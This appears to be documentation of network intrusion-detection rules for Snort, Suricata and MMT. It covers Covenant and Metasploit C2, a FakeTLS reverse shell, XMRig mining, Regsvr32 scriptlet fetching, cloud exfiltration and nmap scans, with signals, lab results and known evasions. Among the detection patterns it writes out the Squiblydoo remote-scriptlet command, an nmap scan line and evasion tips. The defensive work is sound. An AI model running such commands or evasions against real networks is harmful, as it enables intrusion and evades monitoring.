### Rules 632, 1093530, 1093531, 1094525 and 1094526 — T1104 Multi-Stage Channels (Covenant Grunt default HTTP profile; RDP element not covered)

**Attack.** A Covenant Grunt, the full-featured stage of a multi-stage C2 chain, polls its listener with GET requests to
/en-us/index.html, /en-us/docs.html or /en-us/test.html and posts task output, all shaped by DefaultHttpProfile: a
Cookie "ASPSESSIONID={GUID}; SESSIONID=1552332971750" and a form body
"i=a19ea23062db990386a3a478cb89d52e&data={DATA}&session=...". The capture also lists RDP. The lab trace
(g3-http-c2/covenant.pcap) is a reimplementation of the profile's wire bytes, not a running Covenant server.

**Signal.** Implant to listener. MMT 632: the literal SESSIONID=1552332971750 or
i=a19ea23062db990386a3a478cb89d52e&data= anywhere in the TCP payload, on any port. Snort 1093530 and Suricata 1094525:
the cookie value in the HTTP Cookie header (Suricata also requires ASPSESSIONID=). Snort 1093531 and Suricata 1094526: a
POST body starting with the i=...&data= token. Distinctive because both strings are fixed constants of the default
profile, while real ASP.NET applications issue random session ids. The /en-us/ URLs are not used: they look like
ordinary sites.

**Rule logic.** MMT 632 (signature): delay-0 THEN property, event 1 a bounded memcmp scan of tcp.p_payload for either
constant, event 2 ip.src != ip.dst; it reads the raw payload so a listener on a non-HTTP port is still covered and the
POST body, which MMT-DPI does not expose as http.data here, can be matched. Snort 1093530 and 1093531 (signature, one
file): `alert http`, `flow:to_server,established`; 1093530 `http_cookie` content "SESSIONID=1552332971750"; 1093531
`http_method` POST and `http_client_body` content of the i= token, depth 40. Suricata 1094525 and 1094526 (signature,
one file): `alert http`, `flow:established,to_server`; 1094525 http.cookie content (fast pattern) plus "ASPSESSIONID=";
1094526 http.method POST and http.request_body content with startswith. The cookie and body constants come from
Covenant's DefaultHttpProfile.yaml (lines 26 and 28) at a pinned commit. Lab counts: MMT 632 4 (3 cookie requests and
the POST body), Snort 1093530 3 and 1093531 1, Suricata 1094525 3 and 1094526 1. No engine has a rule for the RDP
element: an RDP session as the remote-access stage carries no tool constant and is the same traffic as the rdp and
rdp-tls benign scenarios.

**Look-alikes.** A site would have to issue exactly that session value or form token; real IIS/ASP cookies are random.
All rules gave 0 alerts on the 12 default scenarios, the lab benign and the other negatives.

**Evasions.** A custom Covenant profile (operators routinely edit URLs, cookie and body template), HTTPS listeners, and
SMB or TCP Grunts evade every rule. The RDP stage is not detected at all. The response-side markers of the profile are
not used.

**Sources.**
- Attack: https://raw.githubusercontent.com/cobbr/Covenant/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml — Covenant DefaultHttpProfile: URLs, cookie, POST body template
- Attack: https://attack.mitre.org/techniques/T1104/ — multi-stage C2 description
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-malware.rules — ET MALWARE Covenant Framework Default HTTP Beacon, sid 2027792 (POST /en-us/ with i=...&data=...&session=)

**References.**
- ATT&CK: T1104 https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- CAPEC: none found — searched: fetch_intel.py T1104 --capec (MITRE CAPEC STIX bundle, no pattern maps to T1104)
- CVE: none found — searched: ATT&CK T1104 page, Covenant profile, ET rule metadata (framework behaviour, no vulnerability)

### Rule 633 — T1665 Hide Infrastructure (Metasploit reverse_http stager behind a proxy, URI checksum)

**Attack.** A Metasploit reverse_http stager or Meterpreter session reaches its handler, often through a proxy or
redirector that hides the real C2, by requesting a random base64url URI. The handler reads the requested mode from the
URI's 8-bit checksum: INITW/INITN 92, INITP 80, INITJ 88, INITPH 84, INIT_CONN 95, CONN 98. The lab trace
(g3-http-c2/msf-http.pcap) is a reimplementation: its stager URI /aaa9 is 4 characters, below the generator's minimum of
5, and the proxy hop (Via: 1.1 proxy.cdn.invalid) is a lab value.

**Signal.** MMT 633 only: an HTTP request URI, client to server, that is one path segment of base64url characters (4 to
128, optional trailing slash), with no dot or query string and not all lowercase, whose byte sum modulo 256 is one of
the six mode values. Random-token single-segment URIs are rare in browsing, and only 6 sums in 256 match; per-request
precision is not high.

**Rule logic.** MMT 633 (heuristic): delay-0 THEN property, event 1 `em_msf_uri(http.uri) == 1`, which checks the shape
and computes checksum8 over the stripped URI as the handler does. The six checksums, the base64url alphabet and the
whole-URI checksum come from Metasploit's uri_checksum.rb (lines 12-18, 63, 71) at a pinned commit; the length floor of
4 rests on the handler accepting any length (lines 38-52) and line 118 noting that 4-character URIs can still match, and
also keeps the lab URI. It raised 3 alerts. No Snort rule: Snort 3 rules have no arithmetic over buffer bytes, so
checksum8 cannot be tested, the user agent is random, and the lab URI and proxy host are lab-only. No Suricata rule:
content and pcre cannot sum bytes, and a Lua script cannot be loaded by the skill's test harness (GAP); even with Lua it
would be a heuristic with about a 1/256 base rate.

**Look-alikes.** Short links, cache-busting tokens and REST object ids (/AbC12x) can collide: about 6 in 256 (2.3%) of
such URIs, a handful of alerts a day per thousand users on networks with token-URL services. Plain words (/login), files
with a dot (/favicon.ico) and multi-segment paths never match. 0 alerts on every benign trace (the 12 default scenarios,
lab browsing, http-delivery, loic http, caldera-http browse). The Via header was not used: it is lab-only and common on
real proxies.

**Evasions.** The rule misses reverse_https (the usual choice), custom LURI prefixes that add a second path segment, a
URI with a query string, the UUID URI split across segments, and C2 fronted by a CDN with TLS. Hiding infrastructure is
a property of where traffic goes, so the proxy hop itself is not detected.

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/rex/payloads/meterpreter/uri_checksum.rb — checksum mode values (L12-18), base64url stripping (L63), whole-URI checksum (L71), minimum length (L30)
- Attack: https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- Detection: https://attack.mitre.org/techniques/T1665/ — detection notes on hidden C2 infrastructure and proxy hops

**References.**
- ATT&CK: T1665 https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- CVE: none found — searched: ATT&CK T1665 page, Metasploit source

### No rule (T1573.002-Encrypted_Channel-SSL) — T1573.002 Encrypted Channel (Metasploit reverse_https over TLS)

**Attack.** A Meterpreter session connects back to a Metasploit reverse_https handler, so commands and output travel
inside TLS. The handler presents a certificate generated per listener by rex-socket. The lab trace
(g3-tls-c2/msf-tls.pcap) is a reimplementation over real TLS 1.2 from Python ssl, with one self-signed certificate (CN
WIN-7PACILN5L1G) that the lab's benign mode shares.

**Signal.** None usable. The application data is encrypted, and the Meterpreter client uses the OS TLS stack, so its
ClientHello has no tool constant. The rex-socket certificate has a random subject, a different random issuer, a random
serial and random validity (ssl.rb lines 19-30, 40-47), and with TLS 1.3 the certificate is encrypted as well. The lab's
CN and JA4 come from the lab's Python stack: lab-only. What is left, a ClientHello without SNI and a self-signed
certificate, is the shape of the tls-nosni and rdp-tls benign look-alikes.

**Rule logic.** No rule was written in any engine. MMT: MMT-DPI exposes no certificate field (server_name, version,
ALPN, SNI-hidden and JA4 only), and a no-SNI or self-signed heuristic is what the look-alike scenarios exist to reject.
Snort: "no SNI plus self-signed" would be a tls-heuristic with a high base rate, at most PARTIAL; judged not defensible.
Suricata: no certificate constant, and the lab certificate is shared with the benign mode, so no certificate rule could
be gated. The ET HUNTING rules 2031932 (issuer CN=MetasploitSelfSignedCA) and 2031933 ("Metasploit" in the subject)
match strings the default rex-socket provider never writes; a Rex subject/issuer-shape heuristic is left as follow-up.

**Look-alikes.** Any TLS client that omits SNI (scripts, IoT, RDP over TLS) against a self-signed server looks the same,
which is why no rule exists.

**Evasions.** Nothing to evade on the wire with a default handler. A non-default certificate provider (rex-socket lines
66-74) changes the certificate again.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1573/002/ — encrypted C2 channel
- Attack: https://raw.githubusercontent.com/rapid7/rex-socket/eb1b53aa830474cc01939dc47397fb6021069d14/lib/rex/socket/ssl.rb — Rex certificate generation: random subject, issuer, serial and validity
- Detection: none found — searched: rulegen/mmt-G3.md, rulegen/snort-G3.md, rulegen/suricata-G3.md and ET Open emerging-hunting (rules 2031932 and 2031933 do not describe a default reverse_https listener)

**References.**
- ATT&CK: T1573.002 https://attack.mitre.org/techniques/T1573/002/ — Encrypted Channel: Asymmetric Cryptography (name and URL from the lab notes in lab/shared/G3)
- CAPEC: none found — searched: no writer looked up CAPEC for this capture
- CVE: none found — searched: the writers' notes for the capture (a TLS channel, no vulnerability)

### Rules 634, 1093540, 1093541, 1093542 and 1094530 — T1001.003 Protocol or Service Impersonation (FakeTLS reverse shell posing as TLS)

**Attack.** FakeTLS (raykaryshyn) makes a raw TCP reverse shell look like TLS 1.3. The client sends a hand-built
ClientHello; the server answers with a random-filled ServerHello and four random-filled records of fixed lengths posing
as EncryptedExtensions, Certificate, CertificateVerify and Finished; commands and output then flow RC4-encrypted in
application-data records with no authentication tag. The client calls srand(time(0)), fills the x25519 key share from
rand(), then re-seeds and fills client_random and session_id alternately, so within one second the key share equals
random and session id interleaved. The lab trace (g3-faketls/attack.pcap) is a reimplementation with glibc rand()
reproduced (a byte-faithful ClientHello); in the lab the commands go client to server, upstream server to client.

**Signal.** MMT 634: in the ClientHello, key_share x25519 key[2i] = client_random[i] and key[2i+1] = session_id[i] for i
= 0..15, any port; a real TLS stack draws these independently, so a chance match is 2^-256. Suricata 1094530: the first
bytes of the stream, the fixed cipher list 1302/1303/1301/00ff, and the first four key-share bytes equal to random[0],
session_id[0], random[1], session_id[1] (2^-32 by chance). Snort takes the other side: 1093541 (with helper 1093540) a
server segment starting with an application-data record of length 0x0343 after one of length 0x0017, the fake handshake
sizes; 1093542 a record header 17 03 03 00 LL with 0 < LL < 9 in either direction, shorter than any real TLS 1.3 record
(one inner type byte plus an AEAD tag of at least 8).

**Rule logic.** MMT 634 (signature): delay-0 THEN, `em_faketls(tcp.p_payload, tcp.payload_len)` parses the record, skips
ciphers and compression, walks to key_share (0x0033) and the x25519 entry, and compares 32 bytes, every step bounded.
Snort file 1093540 (heuristic; class tls-heuristic): helper 1093540 (noalert) `flow:to_client,established`, content |17
03 03 00 17| depth 5, flowbits set; 1093541 flowbits isset and |17 03 03 03 43| depth 5 (rests on tool constants);
1093542 `flow:established`, |17 03 03 00| depth 4 and two byte_tests on the length (rests on a protocol invariant).
Suricata 1094530 (signature): `alert tcp`, `flow:established,to_server`, anchored contents at offsets 0, 5, 43 and 76,
four byte_extract and four relative byte_test equalities after the key_share header. Constants: MMT and Suricata from
FakeTLS client.c (srand and rand fills lines 61-64 and 77-81, record header, cipher list, key_share template); Snort's
record lengths from server.go (lines 72, 78, 126) and the minimum of 9 from RFC 8446 and RFC 6655. Lab counts: MMT 1,
Snort 1093541 1 and 1093542 1, Suricata 2.

**Look-alikes.** Every real TLS 1.3 ClientHello has an x25519 key share, but none with this relation; OpenSSL 3
TLS-1.3-only clients share the cipher list and extension block, so Suricata requires the interleave (that look-alike is
UNTESTED; a control rule testing other key bytes gave 0 alerts on the attack trace, so the byte tests are not vacuous).
A real TLS 1.3 server with an 835-byte Certificate record written in its own segment would match Snort 1093541:
UNTESTED, no benign TLS 1.3 trace. All rules gave 0 alerts on tls-nosni, rdp-tls, tls-retry-reset, browser-cdn-burst and
the lab TLS benign.

**Evasions.** A variant that seeds once or reads /dev/urandom evades MMT and Suricata, as does srand straddling a second
boundary (rare). Padding records to 9 bytes or more evades 1093542; changed lengths or a real AEAD evade both Snort
rules, which also need record headers at segment starts. A ClientHello split across segments evades MMT 634.

**Sources.**
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/client.c — ClientHello construction, srand/rand use, untagged RC4 records
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go — fixed fake-record lengths, RC4 command framing
- Detection: https://www.rfc-editor.org/rfc/rfc8446.txt — section 5.2: record length = content + 1 + AEAD expansion
- Detection: https://www.rfc-editor.org/rfc/rfc6655.txt — AES-CCM-8 adds exactly 8 octets
- Detection: https://attack.mitre.org/techniques/T1001/003/ — detection notes on protocol impersonation and fake TLS handshakes

**References.**
- ATT&CK: T1001.003 https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- CAPEC: none found — searched: fetch_intel.py T1001.003 --capec (MITRE CAPEC STIX bundle, no pattern maps to T1001.003)
- CVE: none found — searched: ATT&CK T1001.003 page, FakeTLS repository (a tool, no vulnerability)

### Rules 635, 636, 1093550, 1093551, 1093552, 1094535 and 1094536 — T1496 Resource Hijacking (XMRig cryptominer over Stratum)

**Attack.** The adversary runs the XMRig Monero miner on a victim and points it at a pool. XMRig speaks Stratum,
newline-delimited JSON-RPC over TCP: a login with wallet, password and its user agent "XMRig/version (OS arch)
libuv/...", then job notifications, share submissions with job_id, nonce and result, and periodic keepalived calls. The
lab trace (g3-xmrig-stratum/attack.pcap) is a reimplementation of XMRig's Client.cpp; it writes spaces after the JSON
colons where XMRig's rapidjson writes compact JSON.

**Signal.** Cleartext Stratum, miner to pool, any port. MMT 635, Snort 1093550, Suricata 1094535: a login request whose
agent starts "XMRig/". MMT 636, Snort 1093551, Suricata 1094536: a "submit" method with job_id, nonce and result
(Suricata also checks an 8-hex nonce and a 64-hex result), the CryptoNote share format of any miner. Snort 1093552:
XMRig's "keepalived" method. Distinctive because the agent string is XMRig's own and ordinary JSON-RPC services
(Ethereum, Bitcoin RPC, LSP) use other method names.

**Rule logic.** MMT 635 (signature) and 636 (policy): delay-0 THEN properties with a bounded em_ scan of tcp.p_payload
(payloads over 64 KiB skipped) plus an ip.src != ip.dst event, whitespace tolerated. Snort 1093550, 1093551 and 1093552
(signature, one file): `alert tcp`, `flow:to_server,established`, contents for "XMRig/" and "agent", for "job_id",
"nonce" and "result", or for "keepalived", each with a whitespace-tolerant pcre on the method value. Suricata 1094535
(signature) and 1094536 (policy), one file: `alert tcp`, `flow:established,to_server`, key contents (fast pattern XMRig/
or "job_id") and pcre for the method and, for 1094536, the hex lengths. Constants come from XMRig at a pinned commit:
Client.cpp (login and agent lines 644-654, submit params lines 221-223 and 249, keepalived line 873), Platform_unix.cpp
line 51 and version.h line 12 for the agent, JsonRequest.cpp line 29 for the method key. Lab counts: MMT 635 1, 636 2;
Snort 1093550 1, 1093551 2, 1093552 1; Suricata 1094535 1, 1094536 1.

**Look-alikes.** The lab benign, generic JSON-RPC on the same port (ping, status, get_info, version), gave 0 alerts in
every engine, as did the 12 default scenarios. The submit rules (636, 1093551, 1094536) fire on any cleartext CryptoNote
miner, including sanctioned mining: mining is the event, hence policy for MMT and Suricata.

**Evasions.** Stratum over TLS (pools on 443, XMRig tls: true) hides all seven rules. A custom --user-agent or rebuilt
APP_NAME evades the login rules but not the submit rules. A mining proxy inside the network moves the traffic;
Bitcoin-style mining.submit is not covered; a JSON object split across segments evades MMT. The download of the miner is
not covered.

**Sources.**
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp — XMRig Stratum client: login/agent, submit params, keepalived
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/kernel/Platform_unix.cpp — user agent format "%s/%s (Linux ..." (line 51)
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/version.h — APP_NAME "XMRig" (line 12)
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-coinminer.rules — ET COINMINER Crypto Coin Miner Login (method login + agent)
- Detection: https://attack.mitre.org/techniques/T1496/ — DET0267: outbound connections to mining pools

**References.**
- ATT&CK: T1496 https://attack.mitre.org/techniques/T1496/ — Resource Hijacking
- CAPEC: none found — searched: fetch_intel.py T1496 --capec (MITRE CAPEC STIX bundle, no pattern maps to T1496)
- CVE: none found — searched: ATT&CK T1496 page, XMRig source (no vulnerability)

### Rules 637 and 1094540 — T1218.010 System Binary Proxy Execution: Regsvr32 (Squiblydoo scriptlet fetch, cleartext variant of a TLS capture)

**Attack.** In Squiblydoo, `regsvr32 /s /n /u /i:URL scrobj.dll` makes Windows download a remote .sct COM scriptlet and
run its script through the signed regsvr32 binary, bypassing application allow-listing. The capture metadata says TLS;
the lab trace (g3-http-c2/regsvr32.pcap) is a reimplementation of the cleartext HTTP variant (GET /backdoor.sct,
scriptlet in the response). Both rules target that cleartext variant and are not expected to fire on the TLS capture.

**Signal.** Server to client, cleartext. MMT 637: a TCP payload holding "<scriptlet" and "<registration"
(case-insensitive), in an HTTP response or any cleartext TCP. Suricata 1094540: an HTTP response body with a
script-component root ("<scriptlet" or "<component"), a "<registration" element and a "<script" block. A Windows Script
Component definition is a format web servers have no reason to deliver; it is real activity whenever it fires.

**Rule logic.** MMT 637 (policy; class file-download-policy): delay-0 THEN, event 1 `em_scriptlet(tcp.p_payload)`, two
bounded case-insensitive scans. Suricata 1094540 (policy; class file-download-policy): `alert http`,
`flow:established,to_client`, file.data content "<registration" (nocase, fast pattern), pcre
<(?:scriptlet|component)[\s>], then content "<script". Constants: MMT's remote .sct use from the LOLBAS Regsvr32 entry
(line 7) and the element names from Atomic Red Team's RegSvr32.sct (lines 2-3), both fetched from master; Suricata's
"<registration" and "<component" from Microsoft's Script Component File Contents page, "<scriptlet" lab-only (the legacy
root name used by public Squiblydoo examples). Lab counts: MMT 2, Suricata 2 (the two .sct responses). No Snort rule:
the writer read the TLS protocol column as binding; over TLS the .sct path, body and user agent are encrypted and only
an attacker-chosen SNI remains, and the cleartext lab variant was deliberately not targeted.

**Look-alikes.** Legitimate .wsc or .sct components served over HTTP would match; they are rare today. HTML pages carry
"<script" but not "<registration". The class look-alike http-exe-download ran informationally (MMT) or as --extra
(Suricata) with 0 alerts; 0 on every gating trace.

**Evasions.** HTTPS URLs (the capture's own variant) hide both rules. Compression or chunking that the engine does not
decode, tags split across segments (MMT), a scriptlet loaded from a local path or SMB share, obfuscated XML that splits
tag names, and a scriptlet without a registration element also evade.

**Sources.**
- Attack: https://raw.githubusercontent.com/LOLBAS-Project/LOLBAS/db83c335cbba9861f2e0b3e42a2b89e0f42ca51d/yml/OSBinaries/Regsvr32.yml — LOLBAS Regsvr32: remote .sct execution with scrobj.dll (line 7)
- Attack: https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/src/RegSvr32.sct — scriptlet format: scriptlet element (L2), registration element (L3)
- Attack: https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/windows-scripting/7531dsc9(v=vs.84) — Script Component File Contents: component, registration and script elements
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-malware.rules — ET MALWARE Likely Malicious Windows SCT Download and Windows Scriptlet rules
- Detection: https://attack.mitre.org/techniques/T1218/010/ — detection notes: network connections made by regsvr32.exe

**References.**
- ATT&CK: T1218.010 https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32
- CVE: none found — searched: ATT&CK T1218.010 page, LOLBAS Regsvr32 entry

### Rules 638, 1093560 and 1094545 — T1537 Transfer Data to Cloud Account (OneDrive over HTTPS, presence-only)

**Attack.** The adversary syncs, shares or uploads collected data to a OneDrive account they control, so the transfer is
ordinary HTTPS to Microsoft's OneDrive service and both content and destination account are encrypted. The capture's
protocol column says TCP; all three writers read it as TLS to the provider. The lab trace
(g3-tls-c2/cloud-onedrive.pcap) is a reimplementation over real TLS 1.2 that carries the OneDrive server name as its
marker.

**Signal.** TLS handshake, client to server. MMT 638: ssl.server_name equal to onedrive.com, onedrive.live.com,
storage.live.com, files.1drv.com or a subdomain of one (on msf-tls, which has no SNI, MMT reported the certificate CN in
that field). Snort 1093560: the ClientHello server_name entry `00 00 11` followed by "onedrive.live.com". Suricata
1094545: tls.sni exactly onedrive.live.com. None is distinctive of an attack: they show that OneDrive is in use, not
what is moved or to whose account.

**Rule logic.** MMT 638 (presence-only): delay-0 THEN, `em_onedrive(ssl.server_name)`, exact or subdomain match,
case-insensitive; host list from Microsoft's required-URLs page. Snort 1093560 (presence-only): `alert tcp`,
`flow:to_server,established`, `ssl_state:client_hello`, content |00 00 11|onedrive.live.com (fast_pattern); the length
prefix stops names such as xonedrive.live.com.evil. Its header calls the host name lab-only (no fetched Microsoft page
listed it for that writer); the entry encoding is from RFC 6066 section 3. Suricata 1094545 (presence-only): `alert
tls`, `flow:established,to_server`, tls.sni bsize 17 and content onedrive.live.com nocase, the host taken from
Microsoft's required-URLs table. Each rule raised 3 alerts (3 handshakes); cloud-gdrive gave 0.

**Look-alikes.** Every benign OneDrive client matches; no rule can tell the attacker's account from the user's own. MMT
638, with its wider host list, fires for nearly every Windows workstation with OneDrive sync, daily. Snort and Suricata,
on the web host only, fire on every browser session to consumer OneDrive (tens to hundreds of flows per user per day
where it is used). The default set has no OneDrive traffic: 0 alerts in every engine.

**Evasions.** Encrypted Client Hello, domain fronting through another Microsoft front end, Graph API transfers, OneDrive
for Business on *.sharepoint.com, other cloud providers and a TLS-terminating proxy evade all three. Snort and Suricata
also miss the sync-client and API hosts (*.onedrive.com, *.files.1drv.com, api.onedrive.com) that MMT covers.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1537/ — transfer of data to another cloud account on the same service; OneDrive external sharing analytic AN1581
- Attack: https://learn.microsoft.com/en-us/sharepoint/required-urls-and-ports — OneDrive hosts (onedrive.com, onedrive.live.com, *.onedrive.live.com, *.files.1drv.com, storage.live.com)
- Detection: https://www.rfc-editor.org/rfc/rfc6066.txt — SNI ServerName encoding read by the Snort rule
- Detection: none found — searched: ET Open emerging-malware, emerging-info, emerging-hunting rule files (no onedrive.live.com SNI rule), web search

**References.**
- ATT&CK: T1537 https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- CAPEC: none found — searched: fetch_intel.py T1537 --capec (MITRE CAPEC STIX bundle, no pattern maps to T1537)
- CVE: none found — searched: ATT&CK T1537 page (legitimate service, no vulnerability)

### Rule 639 — T1567.002 Exfiltration to Cloud Storage (Google Drive API over HTTPS, presence-only)

**Attack.** The adversary exfiltrates files to Google Drive through the Drive API upload endpoint
https://www.googleapis.com/upload/drive/v3/files, over HTTPS. The capture's protocol column says TCP; the writers read
it as TLS to the provider. The lab trace (g3-tls-c2/cloud-gdrive.pcap) is a reimplementation over real TLS 1.2 that
carries the Google API server name.

**Signal.** MMT 639 only: a TLS handshake, client to server, whose ssl.server_name is www.googleapis.com, the host of
the Drive upload endpoint. The upload path is encrypted, so this is presence of Google API traffic, not of a Drive
upload; it is not distinctive of an attack.

**Rule logic.** MMT 639 (presence-only): delay-0 THEN, event 1 `em_gapi(ssl.server_name)`, an exact case-insensitive
comparison; the host comes from Google's Drive upload guide (fetched HTML line 5698). It raised 3 alerts; cloud-onedrive
gave 0. No Snort rule and no Suricata rule: both writers found the SNI the only visible marker, and Snort's writer
checked the Google API discovery directory, which lists other APIs on www.googleapis.com (compute and oauth2 besides
drive), so a match would fire on Google sign-in traffic and does not even show Drive use. Both judged it not defensible
even as presence-only.

**Look-alikes.** Every Google API client (Chrome components, Android, Google Drive for desktop, SaaS integrations,
OAuth2 sign-in) opens TLS to www.googleapis.com: thousands of flows a day on a typical enterprise network. The default
set has no Google traffic, so 0 alerts there.

**Evasions.** Encrypted Client Hello, the other Drive hosts (content.googleapis.com, drive.google.com through the web
UI), rclone through another endpoint, domain fronting and other cloud providers evade it.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1567/002/ — exfiltration to cloud storage services
- Attack: https://developers.google.com/drive/api/guides/manage-uploads — Drive uploads go to https://www.googleapis.com/upload/drive/v3/files
- Detection: https://developers.google.com/workspace/drive/api/guides/manage-uploads — Drive upload endpoint on www.googleapis.com (fetched HTML line 5698)
- Detection: https://www.googleapis.com/discovery/v1/apis — Google API directory: www.googleapis.com is shared with other APIs (compute, oauth2)

**References.**
- ATT&CK: T1567.002 https://attack.mitre.org/techniques/T1567/002/ — Exfiltration Over Web Service: Exfiltration to Cloud Storage
- CVE: none found — searched: ATT&CK T1567.002 page

### No rule (T1585.001-Establish_Accounts-TCP) — T1585.001 Establish Accounts: Social Media (sign-up on Facebook, GitHub or Microsoft)

**Attack.** Before an operation, the adversary creates accounts on social-media and developer sites (Facebook, GitHub,
Microsoft) to build personas for later use. The sign-up is the site's normal registration form, reached over HTTPS. The
lab trace (g3-http-c2/social.pcap) is a reimplementation that sends a cleartext POST /signup with a brand Host header
(github.com), which is not how these sites are reached.

**Signal.** None usable. Over TLS only the site's SNI (github.com, www.facebook.com) is visible, identical to logging in
or browsing by every benign user. The request content that would show an account creation is encrypted, and even in
clear it carries no adversary marker.

**Rule logic.** No rule was written in any engine. MMT, Snort and Suricata all judged that account creation is ordinary
user web activity with no defensible network signal: an SNI rule would fire on every visit to the site, and a rule on
the lab's cleartext POST /signup would match traffic that does not occur on the real sites. ATT&CK puts detection for
this technique at monitoring social media for personas, not at the network.

**Look-alikes.** Every user who signs up, logs in or browses on these sites looks the same, which is why no rule exists.

**Evasions.** Nothing to evade: the evidence is on the platforms (account metadata, persona activity), not on the
victim's network.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1585/001/ — establishing social-media accounts; detection by monitoring social media, not packet content
- Detection: none found — searched: rulegen/mmt-G3.md, rulegen/snort-G3.md, rulegen/suricata-G3.md (no network signal; platform-side evidence only)

**References.**
- ATT&CK: T1585.001 https://attack.mitre.org/techniques/T1585/001/ — Establish Accounts: Social Media
- CAPEC: none found — searched: no writer looked up CAPEC for this capture
- CVE: none found — searched: ATT&CK T1585.001 page cited by the writers (ordinary account creation, no vulnerability)

### Rules 650, 1093590 and 1094590 — T1018 Remote System Discovery (nmap SYN scan of a host's top ports)

**Attack.** From a foothold the attacker runs nmap as root against another host, here `nmap -sS -sV --version-light
--top-ports 100`. nmap sends a raw TCP SYN to each port, reads SYN/ACK (open) or RST (closed) and never completes the
handshake, then connects to the open ports for versions. The result is a list of reachable systems and services for
lateral movement. The lab trace (nmap-scan) is real nmap 7.94SVN traffic; the capture's ARP-only host sweep (nmap-sweep)
is not targeted, because the capture's protocol column says TCP.

**Signal.** TCP, scanner to target: SYN-only segments with no payload, built by nmap's raw-packet engine, with TCP
window 1024 and a 24-byte TCP header whose only option is MSS 1460 (`02 04 05 b4`). MMT 650 reads `tcp.window`,
`tcp.data_offset` 6 and `tcp.mss` 1460, two such probes from one source to one host on different ports within 1 s. Snort
1093590 keys on window 1024, ACK 0 and no payload, 20 SYNs from one source in 10 s. Suricata 1094590 adds the 24-byte
header and the MSS option bytes to that shape, with the same count. Distinctive because nmap sets the window to 1024
when the caller passes 0 (`tcpip.cc`) and gives SYN probes only the MSS option, while OS stacks open connections with
windows of 8192 to 65535 and several options (SACK permitted, timestamps, window scale).

**Rule logic.** MMT 650: a THEN property with delay 0-1 s; event 1 requires `tcp.flags == 2`, `tcp.window == 1024`,
`tcp.data_offset == 6` and `tcp.mss == 1460`; event 2 the same shape with the same `ip.src` and `ip.dst` and another
destination port. Each further probe completes an instance: 99 alerts on nmap-scan. Snort 1093590: `alert tcp any any ->
any any`, `flow:stateless`, `flags:S,12`, `ack:0`, `window:1024`, `dsize:0`, `detection_filter:track by_src, count 20,
seconds 10` (80 alerts). Suricata 1094590: the same plus `tcp.mss:1460` and `tcp.hdr; bsize:24; content:"|02 04 05 b4|";
offset:20; depth:4;` (80 alerts). Strength: signature for 650, 1093590 and 1094590. Constants: window 1024 and the MSS
option come from the nmap source (`tcpip.cc` line 607, `nmap.h` line 163, `scan_engine_raw.cc` line 1213, cited at
master commit f08261e3 because 7.94SVN has no tag; Snort cites lines 606 and 1212 on unpinned master); the 20-in-10-s
count of the Snort and Suricata rules is lab-only; MMT's two probes in 1 s is a design choice fixed before the first
run.

**Look-alikes.** Normal client connects (scan-benign, browser-cdn-burst, the other G4 and batch-2 traces, plus the G1-G3
traces for MMT) gave 0 alerts in all three engines: their SYNs carry OS windows and options. internet-scan,
tls-retry-reset and tls-retry-reset-nat are excluded from the gate for scan rules and gave 0 when run as informational
extras. Authorised nmap scans with default options (asset inventory) alert like hostile ones. The Snort writer expects
raw scanners that reuse window 1024 (masscan, some vulnerability scanners) to fire 1093590; the Suricata writer notes
that masscan and ZMap send other options, which its header-length test does not match.

**Evasions.** `nmap --win` or `--data-length`, connect scans (`-sT`, OS-stack SYNs), and slow scans (`-T0`,
`--scan-delay`: under 20 SYNs per 10 s for Snort and Suricata, more than 1 s between probes to a host for MMT) are
missed. The ARP ping sweep (`-sn`, nmap-sweep) gave 0 everywhere; Snort and Suricata have no ARP rule protocol. One
probe per host across many hosts misses MMT 650, whose chain is per host. Decoys (`-D`) still fire Snort, by decoy
source.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1018/ — remote system discovery: listing other systems for later lateral movement
- Attack: https://attack.mitre.org/techniques/T1046/ — network service discovery by port scan
- Attack: https://raw.githubusercontent.com/nmap/nmap/f08261e38d4ae6c61279f816d123a8014ed06c88/tcpip.cc — line 607, window 1024 default for raw probes
- Attack: https://raw.githubusercontent.com/nmap/nmap/f08261e38d4ae6c61279f816d123a8014ed06c88/nmap.h — line 163, TCP_SYN_PROBE_OPTIONS (MSS 1460 only)
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-scan.rules — ET SCAN NMAP -sS window 1024 (sid 2009582, commented out in ET Open): SYN, ack 0, window 1024

**References.**
- ATT&CK: T1018 https://attack.mitre.org/techniques/T1018/ — Remote System Discovery; T1046 https://attack.mitre.org/techniques/T1046/ — Network Service Discovery
- CAPEC: none found — searched: the ATT&CK T1018 and T1046 pages (Suricata writer; the MMT and Snort writers did not look)
